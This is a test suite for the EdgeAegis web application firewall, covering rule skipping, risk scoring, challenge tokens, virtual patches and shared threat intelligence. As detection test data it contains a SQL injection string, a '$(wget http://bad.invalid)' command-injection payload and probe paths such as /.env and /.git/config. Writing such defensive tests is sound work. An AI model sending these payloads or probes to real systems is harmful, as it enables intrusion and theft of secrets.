/**
 * Verification suite for all self-developed EdgeAegis security mechanisms.
 * Runs with zero external dependencies on Node.js 18+.
 */
import assert from "node:assert/strict";
import { webcrypto } from "node:crypto";
if (!globalThis.crypto) globalThis.crypto = webcrypto;

import { createAdaptiveRisk, normalizeIpBucket, normalizePathTemplate, deriveClientIdentity } from "../src/adaptive-risk.js";
import { createChallengeEngine } from "../src/challenge.js";
import { createVirtualPatchEngine } from "../src/virtual-patch.js";
import { createSharedIntelClient, sanitizeIntelSignal } from "../src/shared-intel.js";
import { createIntelServer } from "../src/intel-server.js";
import { createShield } from "../src/shield.js";
import { createRequestFeatureScannerForRequest } from "../src/request-features.js";
import { compileSecLang, executeSecLang } from "../scr/seclang/index.js";

// Compiled phase jumps must preserve SecLang skipAfter and skip semantics.
{
  const program = compileSecLang([
    "SecRuleEngine On",
    'SecRule REQUEST_URI "@contains /marker" "id:100,phase:1,pass,nolog,skipAfter:END-MARKER"',
    'SecRule REQUEST_URI "@contains /marker" "id:101,phase:1,deny,status:417"',
    "SecMarker END-MARKER",
    'SecRule REQUEST_URI "@contains /marker" "id:102,phase:1,deny,status:418"',
    'SecRule REQUEST_URI "@contains /id-target" "id:200,phase:1,pass,nolog,skipAfter:202"',
    'SecRule REQUEST_URI "@contains /id-target" "id:201,phase:1,pass,nolog"',
    'SecRule REQUEST_URI "@contains /id-target" "id:202,phase:1,deny,status:419"',
    'SecRule REQUEST_URI "@contains /id-target" "id:203,phase:1,deny,status:420"',
    'SecRule REQUEST_URI "@contains /missing-target" "id:300,phase:1,pass,nolog,skipAfter:MISSING"',
    'SecRule REQUEST_URI "@contains /missing-target" "id:301,phase:1,deny,status:421"',
    'SecRule REQUEST_URI "@contains /numeric-skip" "id:400,phase:1,pass,nolog,skip:2"',
    'SecRule REQUEST_URI "@contains /numeric-skip" "id:401,phase:1,deny,status:422"',
    'SecRule REQUEST_URI "@contains /numeric-skip" "id:402,phase:1,deny,status:423"',
    'SecRule REQUEST_URI "@contains /numeric-skip" "id:403,phase:1,deny,status:424"',
  ].join("\n"), { strict: true });
  try {
    const inspect = (path) => executeSecLang(program, {
      url: `https://test.invalid${path}`,
      method: "GET",
      headers: new Headers(),
    });
    const marker = inspect("/marker");
    assert.equal(marker.blocked, true);
    assert.equal(marker.status, 418, "skipAfter must resume immediately after the marker");
    assert.equal(marker.matched.at(-1), "102");
    const ruleId = inspect("/id-target");
    assert.equal(ruleId.blocked, true);
    assert.equal(ruleId.status, 420, "skipAfter by rule ID must skip the target rule too");
    assert.equal(ruleId.matched.at(-1), "203");
    assert.equal(inspect("/missing-target").blocked, false, "a missing skip target skips the remainder of its phase");
    const numeric = inspect("/numeric-skip");
    assert.equal(numeric.blocked, true);
    assert.equal(numeric.status, 424, "numeric skip counts executable rules");
    assert.equal(numeric.matched.at(-1), "403");
  } finally {
    program.dispose();
  }
}

// 1. Adaptive risk & cross-request behavioral correlation
{
  assert.equal(normalizeIpBucket("2001:db8:abcd:0012::1", 64), "2001:0db8:abcd:0012::/64");
  assert.equal(normalizeIpBucket("::ffff:198.51.100.23", 64), "198.51.100.23");
  assert.equal(deriveClientIdentity("::ffff:198.51.100.23"), deriveClientIdentity("198.51.100.23"));
  assert.equal(normalizePathTemplate("/api/users/12345/profile"), "/api/users/:id/profile");
  assert.equal(normalizePathTemplate("/items/550e8400-e29b-41d4-a716-446655440000"), "/items/:uuid");
  assert.equal(
    deriveClientIdentity("203.0.113.10", { sessionId: "sessA" }),
    "203.0.113.10|s:sessA",
  );

  const engine = createAdaptiveRisk({
    mode: "enforce",
    capacity: 100,
    threshold: 10,
    halfLifeMs: 60_000,
    dedupWindowMs: 5_000,
    benignPathDiversity: 4,
    routeBaselines: [{ prefix: "/admin", riskMultiplier: 1.5 }],
  });

  // Normal path variety alone must NOT trigger block/challenge
  for (let i = 0; i < 8; i++) {
    const r = engine.observe("198.51.100.1", `/docs/page-${i}`, 1000 + i * 500, { method: "GET", userAgent: "Mozilla/5.0" });
    assert.equal(r.blocked, false, "Benign path diversity must not block");
    assert.equal(r.challenged, false, "Benign path diversity must not challenge");
  }

  // Probe paths + path changes MUST participate in scoring (fixes old bug!)
  let probeDecision;
  for (const p of ["/.env", "/.git/config", "/wp-login.php", "/adminer.php", "/phpinfo.php", "/.htaccess"]) {
    probeDecision = engine.observe("198.51.100.2", p, 10_000, { method: "GET", userAgent: "curl/8.0" });
  }
  assert.ok(probeDecision.score > 5, "Probe sequence must accumulate risk score");
  assert.ok(probeDecision.factors.probe_path > 0, "probe_path factor must be recorded");
  assert.ok(probeDecision.pathChanges >= 5, "pathChanges must be tracked");

  // Dedup dampens duplicate same-rule hits within cooldown window
  const a1 = engine.attack("198.51.100.3", 20_000, { ruleId: "942100", category: "sqli", severity: "high", path: "/search" });
  const a2 = engine.attack("198.51.100.3", 20_500, { ruleId: "942100", category: "sqli", severity: "high", path: "/search" });
  assert.equal(a1.deduplicated, false);
  assert.equal(a2.deduplicated, true);
  assert.ok(a2.score - a1.score < 1.0, "Duplicate attack inside cooldown must be dampened");

  // Poisoning resistance: fake normal requests cannot instantly erase attack score
  const beforeNormal = engine.observe("198.51.100.3", "/ok", 21_000).score;
  const afterNormal = engine.observe("198.51.100.3", "/ok2", 21_500).score;
  assert.ok(afterNormal >= beforeNormal * 0.9, "Fake normal traffic must not wipe attack score");

  // Policy update & rollback
  const prevVersion = engine.getPolicyVersion();
  engine.updatePolicy({ version: "2.0.0", threshold: 20 });
  assert.equal(engine.getPolicyVersion(), "2.0.0");
  engine.rollbackPolicy();
  assert.equal(engine.getPolicyVersion(), prevVersion);

  // Cross-node delta export & merge
  const delta = engine.exportDelta(0);
  assert.ok(delta.length > 0);
  const peer = createAdaptiveRisk({ mode: "enforce", threshold: 10 });
  assert.ok(peer.mergeRemoteState(delta, 25_000) > 0);

  const tuning = createAdaptiveRisk({
    mode: "enforce",
    threshold: 12,
    actions: { observe: 5, rateLimit: 9, challenge: 14, block: 21, tempBan: 30 },
  });
  for (let i = 0; i < 50; i++) tuning.observe("198.51.100.88", "/safe", 50_000 + i * 100, { method: "GET" });
  const beforeTune = tuning.getPolicy();
  tuning.recordFalsePositive("198.51.100.88", 56_000);
  tuning.recordFalsePositive("198.51.100.88", 56_001);
  tuning.recordFalsePositive("198.51.100.88", 56_002);
  const afterTune = tuning.getPolicy();
  assert.equal(afterTune.threshold, beforeTune.threshold + 1);
  for (const action of Object.keys(beforeTune.actions)) {
    const ceiling = Math.max(beforeTune.maxThreshold, { observe: 4, rateLimit: 8, challenge: 12, block: 18, tempBan: 26 }[action]);
    assert.equal(afterTune.actions[action], Math.min(ceiling, beforeTune.actions[action] + 1),
      `enforce ${action} cutoff follows false-positive tuning within its ceiling`);
  }
}

// 2. Active security challenge (Web Crypto HMAC-SHA256, key rotation, replay protection)
{
  const challenge = createChallengeEngine({
    enabled: true,
    activeKeyId: "k2",
    keys: {
      k1: "old-secret-key-at-least-16-bytes",
      k2: "new-secret-key-at-least-16-bytes",
    },
    ttlMs: 30_000,
    rateLimitMax: 5,
  });

  const longNonce = await challenge.verifyApiSignature(new Request("https://example.com/api", {
    headers: {
      "x-edgeaegis-ts": String(Date.now()),
      "x-edgeaegis-nonce": "x".repeat(129),
      "x-edgeaegis-sig": "invalid",
    },
  }), new Uint8Array());
  assert.equal(longNonce.reason, "invalid_nonce");
  const shortNonce = await challenge.verifyApiSignature(new Request("https://example.com/api", {
    headers: {
      "x-edgeaegis-ts": String(Date.now()),
      "x-edgeaegis-nonce": "short",
      "x-edgeaegis-sig": "invalid",
    },
  }), new Uint8Array());
  assert.equal(shortNonce.reason, "invalid_nonce");
  const nonIntegerTimestamp = await challenge.verifyApiSignature(new Request("https://example.com/api", {
    headers: {
      "x-edgeaegis-ts": "1700000000.5",
      "x-edgeaegis-nonce": "nonce-1234",
      "x-edgeaegis-sig": "invalid",
    },
  }), new Uint8Array());
  assert.equal(nonIntegerTimestamp.reason, "invalid_timestamp");

  const issued = await challenge.issueChallenge({
    identity: "198.51.100.5",
    sessionBind: "sess123",
    purpose: "browser",
    scope: "/api/data",
  }, 1000);
  assert.equal(issued.issued, true);

  // Wrong scope rejected
  const badScope = await challenge.verifyChallengeToken(issued.token, {
    sessionBind: "sess123",
    purpose: "browser",
    scope: "/other",
  }, 2000);
  assert.equal(badScope.valid, false);
  assert.equal(badScope.reason, "scope_mismatch");

  // Echoing the signed token alone is insufficient: solve the PoW challenge.
  const echo = await challenge.verifyChallengeToken(issued.token, {
    sessionBind: "sess123", purpose: "browser", scope: "/api/data",
  }, 2000);
  assert.equal(echo.valid, false);
  assert.equal(echo.reason, "missing_or_invalid_proof");
  let proof;
  for (let i = 0; i < 200_000; i++) {
    const candidate = i.toString(36);
    const bytes = new Uint8Array(await globalThis.crypto.subtle.digest("SHA-256", new TextEncoder().encode(`${issued.token}:${candidate}`)));
    if (bytes[0] === 0 && (bytes[1] & 0xf0) === 0) { proof = candidate; break; }
  }
  assert.ok(proof, "Must solve bounded browser challenge");
  // Valid PoW + signed token accepted once
  const ok = await challenge.verifyChallengeToken(issued.token, {
    sessionBind: "sess123",
    purpose: "browser",
    scope: "/api/data", proof,
  }, 2000);
  assert.equal(ok.valid, true);

  // Replay rejected
  const replay = await challenge.verifyChallengeToken(issued.token, {
    sessionBind: "sess123",
    purpose: "browser",
    scope: "/api/data", proof,
  }, 2500);
  assert.equal(replay.valid, false);
  assert.equal(replay.reason, "replayed_nonce");
}

// Binary headers are only hints. Unknown bytes still get deep inspected, while
// an actual binary magic prefix skips libinjection but retains high-confidence signatures.
{
  let deepCalls = 0;
  const spoofed = createRequestFeatureScannerForRequest(new Request("https://example.com/upload", {
    method: "POST",
    headers: { "content-type": "application/octet-stream", "content-encoding": "gzip" },
  }), { inspectInjectionText: () => { deepCalls++; return { sqli: { matched: true, fingerprint: "sql" } }; } });
  spoofed.write(new TextEncoder().encode("1 UNION SELECT password FROM users"));
  const spoofedResult = spoofed.finish();
  assert.ok(spoofedResult.hits.some((hit) => hit.family === "sqli"));
  assert.ok(!spoofedResult.families.includes("binary-content"));
  assert.ok(deepCalls > 0, "unverified content headers cannot suppress deep inspection");

  deepCalls = 0;
  const binary = createRequestFeatureScannerForRequest(new Request("https://example.com/upload", {
    method: "POST", headers: { "content-type": "application/octet-stream" },
  }), { inspectInjectionText: () => { deepCalls++; return { sqli: { matched: true, fingerprint: "sql" } }; } });
  binary.write(Uint8Array.from([0x1f, 0x8b, 0x08, 0, 0, 0, 0, 0, ...new TextEncoder().encode("$(wget http://bad.invalid) ")]));
  const binaryResult = binary.finish();
  assert.equal(deepCalls, 0, "confirmed binary signatures skip the expensive detector");
  assert.ok(binaryResult.hits.some((hit) => hit.family === "rce"), "raw high-confidence signatures remain active for binary bodies");
}

// 3. CVE virtual patching (CRUD, verified gate, user>upstream priority, rollback)
{
  const vp = createVirtualPatchEngine({ enabled: true });
  // Unverified candidate MUST NOT block even if mode: "enforce"
  vp.upsertPatch({
    id: "cand-1",
    cveId: "CVE-2026-9999",
    source: "upstream",
    verified: false,
    mode: "enforce",
    target: "path",
    pattern: "/exploit",
  });
  assert.equal(vp.inspect({ pathname: "/exploit" }), null);

  // Verified patch blocks and marks temporaryMitigation
  vp.upsertPatch({
    id: "verified-1",
    cveId: "CVE-2026-1234",
    source: "user",
    verified: true,
    mode: "enforce",
    target: "path",
    pattern: "^/vuln/",
    methods: ["POST"],
  });
  const missMethod = vp.inspect({ method: "GET", pathname: "/vuln/test" });
  assert.equal(missMethod, null);
  const hit = vp.inspect({ method: "POST", pathname: "/vuln/test" });
  assert.equal(hit.enforced, true);
  assert.equal(hit.temporaryMitigation, true);

  // Rollback restores prior state
  assert.equal(vp.rollback(), true);
  assert.equal(vp.inspect({ method: "POST", pathname: "/vuln/test" }), null);
}

// 4. Distributed shared intelligence (privacy stripping, cross-validation, revocation, self-hosted server)
{
  const sanitized = sanitizeIntelSignal({
    category: "sqli",
    ruleId: "942100",
    cveId: "CVE-2026-0001",
    meta: { cookie: "secret", authorization: "Bearer abc", body: "raw", safeTag: "ok" },
  }, "node-a");
  assert.equal("cookie" in sanitized.meta, false);
  assert.equal("authorization" in sanitized.meta, false);
  assert.equal("body" in sanitized.meta, false);
  assert.equal(sanitized.meta.safeTag, "ok");

  const intel = createSharedIntelClient({
    uploadEnabled: true,
    subscribeEnabled: true,
    autoApplyMode: "high_confidence_block",
    minSourcesForBlock: 2,
    blockConfidenceThreshold: 0.7,
    feedSigningSecret: "integration-test-feed-secret-32-bytes-minimum",
  });
  const r1 = intel.ingest({ sigHash: "deadbeef01", category: "sqli", sourceId: "n1", confidence: 0.95, actionHint: "block" });
  assert.equal(r1.accepted, true);
  // Only 1 source so far -> observe, not block
  assert.equal(intel.lookup("deadbeef01").action, "observe");
  // Second independent source corroborates -> block
  intel.ingest({ sigHash: "deadbeef01", category: "sqli", sourceId: "n2", confidence: 0.95, actionHint: "block" });
  assert.equal(intel.lookup("deadbeef01").action, "block");
  // Revocation immediately removes it
  intel.revoke("deadbeef01");
  assert.equal(intel.lookup("deadbeef01"), null);

  // Smoke test self-hosted intel server
  const server = createIntelServer({ host: "127.0.0.1", port: 0, adminToken: "adm-secret" });
  const addr = await server.start();
  try {
    const res = await fetch(`http://127.0.0.1:${addr.port}/health`);
    assert.equal(res.status, 200);
  } finally {
    await server.close();
  }
}

// 5. Shield integration: non-attack 5xx MUST NOT penalize adaptiveRisk
{
  let riskCalls = 0;
  const mockRisk = {
    observe: () => ({ score: 0, blocked: false, challenged: false, rateLimited: false, action: "allow", reason: "normal", factors: {}, policyVersion: "1" }),
    attack: () => { riskCalls += 1; },
    recordChallengePass: () => {},
    getStats: () => ({ mode: "enforce", trackedIdentities: 0 }),
  };
  const shield = createShield({
    routes: [{ pattern: "/fail", target: "function:fail", methods: ["GET"] }],
    waf: { enabled: true, mode: "block", engine: "crs" },
  }, {
    adaptiveRisk: mockRisk,
    wafInspector: {
      inspect: () => null,
      inspectResponse: async () => ({ rule: { id: "seclang-response-size-limit" }, status: 502, target: "response" }),
    },
    functions: {
      fail: async () => new Response("big", { status: 200 }),
    },
  });
  const res = await shield.handle(new Request("https://example.com/fail"), { clientIp: "198.51.100.99" });
  assert.equal(res.status, 502);
  assert.equal(riskCalls, 0, "Non-attack response size limit MUST NOT penalize adaptiveRisk");
}

// 6. Shared intelligence must require independently corroborated signals and
// a matching local CRS event before escalating monitor mode to blocking.
{
  const intel = createSharedIntelClient({
    autoApplyMode: "high_confidence_block",
    minSourcesForBlock: 2,
    blockConfidenceThreshold: 0.7,
  });
  const signature = sanitizeIntelSignal({
    category: "sqli", ruleId: "942100", pathTemplate: "/search",
  }).sigHash;
  const first = { sigHash: signature, category: "sqli", sourceId: "independent-a",
    confidence: 0.99, actionHint: "block" };
  intel.ingest(first);
  const localInspector = {
    inspect: ({ request }) => new URL(request.url).search.includes("UNION")
      ? { rule: { id: "942100" }, target: "query", status: 403 }
      : null,
  };
  const shield = createShield({
    routes: [{ pattern: "/search", target: "function:ok", methods: ["GET"] }],
    waf: { enabled: true, mode: "monitor", engine: "crs" },
  }, { sharedIntel: intel, wafInspector: localInspector,
    functions: { ok: async () => new Response("ok") } });
  const request = () => new Request("https://example.com/search?q=UNION+SELECT");
  const before = await shield.handle(request(), { clientIp: "198.51.100.22" });
  assert.equal(before.status, 200, "One source must not impose a shared-intel block");
  intel.ingest({ ...first, sourceId: "independent-b" });
  const after = await shield.handle(request(), { clientIp: "198.51.100.22" });
  assert.equal(after.status, 403, "Two authenticated feed sources plus CRS hit should block");
  assert.equal(shield.getStats().blockedSharedIntel, 1);
  const normal = await shield.handle(new Request("https://example.com/search"), {
    clientIp: "198.51.100.22",
  });
  assert.equal(normal.status, 200, "Shared intel must not block unmatched requests");
}

// 6. CVE body detection must remain active in complete CRS mode.
{
  const shield = createShield({
    routes: [{ pattern: "/post", target: "function:ok", methods: ["POST"] }],
    waf: { enabled: true, mode: "block", engine: "crs" },
    virtualPatches: { enabled: true, patches: [{
      id: "body-patch", cveId: "CVE-2026-1234", source: "user", verified: true,
      mode: "enforce", target: "body", pattern: "malicious-payload"
    }] },
  }, {
    wafInspector: { inspect: () => null },
    functions: { ok: async () => new Response("ok") },
  });
  const res = await shield.handle(new Request("https://example.com/post", {
    method: "POST", body: "malicious-payload", headers: {"content-type":"text/plain"},
  }), { clientIp: "198.51.100.100" });
  assert.equal(res.status, 403, "CVE body patch must inspect bounded bytes in full CRS mode");
}

console.log(JSON.stringify({ ok: true, suites: ["adaptive-risk", "challenge", "virtual-patch", "shared-intel", "shared-intel-shield", "shield-integration"] }));
